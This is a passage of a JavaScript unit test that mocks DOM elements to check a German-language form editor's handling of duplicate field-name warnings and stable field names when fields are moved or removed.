      setAttribute: (k, v) => attrs.set(k, String(v)),
      removeAttribute: (k) => attrs.delete(k),
      getAttribute: (k) => attrs.get(k) ?? null,
      addEventListener: (type, fn) => { (listeners.get(type) ?? listeners.set(type, []).get(type)).push(fn); },
      async click() {
        for (const fn of listeners.get('click') ?? []) await fn({ preventDefault() {}, stopPropagation() {} });
      },
      append(...items) { this.children.push(...items); },
      replaceChildren(...items) { this.children = [...items]; },
      querySelectorAll(sel) { return walk(this).filter((c) => matchesSelector(c, sel)); },
      querySelector(sel) { return this.querySelectorAll(sel)[0] ?? null; },
      findAll(pred) { return [this, ...walk(this)].filter(pred); },
    };
    return node;
  };
  globalThis.document = { createElement: makeNode };
  t.after(() => { globalThis.document = prevDocument; });

  const formsCollection = schema({ site: { name: 'S' }, theme: { blocks: { form: { label: 'Formular', fields: [fields.relation('form', 'Formular', 'forms')], render: () => '' } } } }).collections.find((c) => c.name === 'forms');
  const formFieldsDef = formsCollection.fields.find((f) => f.name === 'fields');

  // 1. updateListMeta highlights duplicate field names as warnings (not errors) on fieldset and Feldname wrapper.
  const dupHolder = {
    fields: [
      { type: 'text', label: 'Erstes', name: 'same' },
      { type: 'text', label: 'Zweites', name: 'same' },
    ],
  };
  const dupDom = buildForm([formFieldsDef], dupHolder, { onChange: () => {} });
  const fieldset = dupDom.findAll((n) => n.localName === 'fieldset')[0];
  assert.equal(fieldset.classList.contains('ve-warning'), true, 'list box gets ve-warning');
  assert.equal(fieldset.classList.contains('ve-invalid'), false, 'list box does not get ve-invalid');
  const dupWrapper = dupDom.querySelectorAll('[data-field-path]').find((n) => n.dataset.fieldPath === JSON.stringify(['fields', 1, 'name']));
  assert.ok(dupWrapper, 'duplicate name wrapper exists');
  assert.equal(dupWrapper.classList.contains('ve-warning'), true, 'duplicate field wrapper gets ve-warning');
  assert.equal(dupWrapper.classList.contains('ve-invalid'), false, 'duplicate field wrapper does not get ve-invalid');
  const dupMsg = dupWrapper.querySelector('.ve-field-msg');
  assert.equal(dupMsg.hidden, false);
  assert.equal(dupMsg.classList.contains('ve-warn-text'), true);
  assert.match(dupMsg.textContent, /„same“.*doppelt/);

  // 2. Moving an unnamed field freezes existing resolved names first so neither field's column shifts.
  const moveHolder = {
    fields: [
      { type: 'email', label: 'A' },
      { type: 'email', label: 'B' },
    ],
  };
  const moveDom = buildForm([formFieldsDef], moveHolder, { onChange: () => {} });
  const moveUpButtons = moveDom.findAll((n) => n.localName === 'button' && n.title === 'Nach oben');
  await moveUpButtons[1].click();
  assert.deepEqual(moveHolder.fields.map((f) => [f.label, f.name]), [['B', 'email_2'], ['A', 'email']]);

  const moveDownHolder = {
    fields: [
      { type: 'email', label: 'A' },
      { type: 'email', label: 'B' },
    ],
  };
  const moveDownDom = buildForm([formFieldsDef], moveDownHolder, { onChange: () => {} });
  const moveDownButtons = moveDownDom.findAll((n) => n.localName === 'button' && n.title === 'Nach unten');
  await moveDownButtons[0].click();
  assert.deepEqual(moveDownHolder.fields.map((f) => [f.label, f.name]), [['B', 'email_2'], ['A', 'email']]);

  // 3. Removing an unnamed field freezes existing resolved names first so remaining fields keep their columns.
  const removeHolder = {
    fields: [
      { type: 'email', label: 'A' },
      { type: 'email', label: 'B' },
    ],
  };
  const removeDom = buildForm([formFieldsDef], removeHolder, { onChange: () => {} });
  const removeButtons = removeDom.findAll((n) => n.localName === 'button' && n.title === 'Entfernen');
  await removeButtons[0].click();
  assert.deepEqual(removeHolder.fields.map((f) => [f.label, f.name]), [['B', 'email_2']]);
});
